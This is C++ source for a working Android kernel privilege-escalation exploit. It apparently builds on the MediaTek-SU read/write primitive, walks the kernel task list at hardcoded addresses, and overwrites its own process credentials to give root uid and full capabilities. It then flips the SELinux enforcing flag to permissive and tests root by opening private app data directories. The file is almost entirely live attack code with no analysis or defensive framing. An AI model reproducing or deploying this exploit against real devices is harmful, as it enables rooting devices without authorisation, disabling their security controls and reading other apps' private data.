// Minimal: patch cred, then immediately test access to root-only paths
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cerrno>
#include <unistd.h>
#include <fcntl.h>
#include <memory>
#include <vector>
#include <sys/syscall.h>
#include <cstdarg>
#include "mtk_su.hpp"

static uint64_t rd64v(std::vector<uint8_t>& b, size_t o) { uint64_t v=0; if(o+8<=b.size()) memcpy(&v,&b[o],8); return v; }
static uint32_t rd32v(std::vector<uint8_t>& b, size_t o) { uint32_t v=0; if(o+4<=b.size()) memcpy(&v,&b[o],4); return v; }
static bool iskptr(uint64_t v) { return v >= 0xffffff8000000000ULL; }
static uint64_t va_to_phys(uint64_t va) {
    if (va >= 0xffffffc000000000ULL) return va - 0xffffffc000000000ULL + 0x40000000ULL;
    return va - 0xffffff8008080000ULL + 0x40080000ULL;
}

int main() {
    // pre-open log file as shell first
    int log = open("/data/local/tmp/.probe", O_WRONLY|O_CREAT|O_TRUNC, 0666);
    auto LOG = [&](const char* fmt, ...) {
        if (log < 0) return;
        char b[256]; va_list ap; va_start(ap, fmt);
        int n = vsnprintf(b, sizeof(b), fmt, ap); va_end(ap);
        if (n > 0) { ssize_t w = write(log, b, n); (void)w; }
    };

    pid_t ppid = getpid();
    uint32_t myuid = (uint32_t)getuid();
    char mycomm[17]={0};
    FILE *fp=fopen("/proc/self/comm","r");
    if(fp){fgets(mycomm,sizeof(mycomm),fp);fclose(fp);for(char*p=mycomm;*p;p++)if(*p=='\n')*p=0;}
    LOG("start pid=%d uid=%u comm=%s\n", ppid, myuid, mycomm);

    auto rw = std::make_unique<MTKSu>();
    if(!rw->initialize()){LOG("init fail\n");return 1;}
    auto ib = std::make_unique<std::vector<uint8_t>>();
    if(!rw->read(0xffffff800936ed30ULL,0x800,ib)){LOG("read fail\n");return 1;}

    size_t comm_off=0;
    for(size_t o=0;o+8<=ib->size();o+=8) if(memcmp(&(*ib)[o],"swapper/",8)==0){comm_off=o;break;}
    LOG("comm_off=%zx\n", comm_off);

    uint64_t head=rd64v(*ib,0x368), cur=head;
    size_t clen=strlen(mycomm);
    bool done=false;
    for(int i=0;i<1200&&iskptr(cur)&&!done;i++){
        uint64_t task=cur-0x368;
        auto pb=std::make_unique<std::vector<uint8_t>>();
        if(!rw->read_phys_public(va_to_phys(task),0x800,pb)) break;
        if(memcmp(&(*pb)[comm_off],mycomm,clen)!=0||(*pb)[comm_off+clen]!=0){uint64_t n=rd64v(*pb,0x368);if(n==head)break;cur=n;continue;}
        bool pidok=false;
        for(size_t o=0x300;o+4<=0x500;o+=4) if(rd32v(*pb,o)==(uint32_t)ppid){pidok=true;break;}
        if(!pidok){uint64_t n=rd64v(*pb,0x368);if(n==head)break;cur=n;continue;}
        LOG("matched task=0x%llx\n",(unsigned long long)task);
        for(size_t o=0x300;o+8<=comm_off;o+=8){
            uint64_t a=rd64v(*pb,o);
            if(!iskptr(a)) continue;
            auto c=std::make_unique<std::vector<uint8_t>>();
            if(!rw->read_phys_public(va_to_phys(a),0x48,c)) continue;
            uint32_t u=rd32v(*c,0);
            if(u==0||u>=0x10000) continue;
            bool all=true;
            for(int k=0;k<8;k++) if(rd32v(*c,4+k*4)!=myuid){all=false;break;}
            if(!all) continue;
            uint64_t cp=va_to_phys(a);
            std::vector<uint8_t> z(32,0); auto zp=std::make_unique<std::vector<uint8_t>>(z);
            rw->write_phys_public(cp+4,zp);
            std::vector<uint8_t> sb(8,0); auto sbp=std::make_unique<std::vector<uint8_t>>(sb);
            rw->write_phys_public(cp+0x24,sbp);
            uint64_t ones=~0ULL; std::vector<uint8_t> cs(8); memcpy(cs.data(),&ones,8);
            for(uint64_t off:{0x28ULL,0x30ULL,0x38ULL,0x40ULL}){auto v=std::make_unique<std::vector<uint8_t>>(cs);rw->write_phys_public(cp+off,v);}
            LOG("patched cred 0x%llx\n",(unsigned long long)a);
            done=true;
        }
    }
    if(!done){LOG("no cred patched\n");if(log>=0)close(log);return 1;}

    // selinux permissive
    std::vector<uint8_t> zb(4,0); auto zp=std::make_unique<std::vector<uint8_t>>(zb);
    bool sok = rw->write_phys_public(va_to_phys(0xffffff800967867cULL), zp);
    LOG("selinux write=%d\n",(int)sok);
    rw->cleanup();

    // Now test as root
    long u=syscall(174);
    LOG("getuid=%ld geteuid=%ld\n", u, (long)syscall(175));

    int d1=open("/data/data",O_RDONLY|O_DIRECTORY);
    LOG("open(/data/data)=%d errno=%d\n",d1,errno);
    if(d1>=0) close(d1);

    int d2=open("/data/data/com.android.settings",O_RDONLY|O_DIRECTORY);
    LOG("open(settings)=%d errno=%d\n",d2,errno);
    if(d2>=0) close(d2);

    int f1=open("/system/build.prop",O_RDONLY);
    LOG("open(/system/build.prop)=%d errno=%d\n",f1,errno);
    if(f1>=0) close(f1);

    if(log>=0){fsync(log);close(log);}
    return 0;
}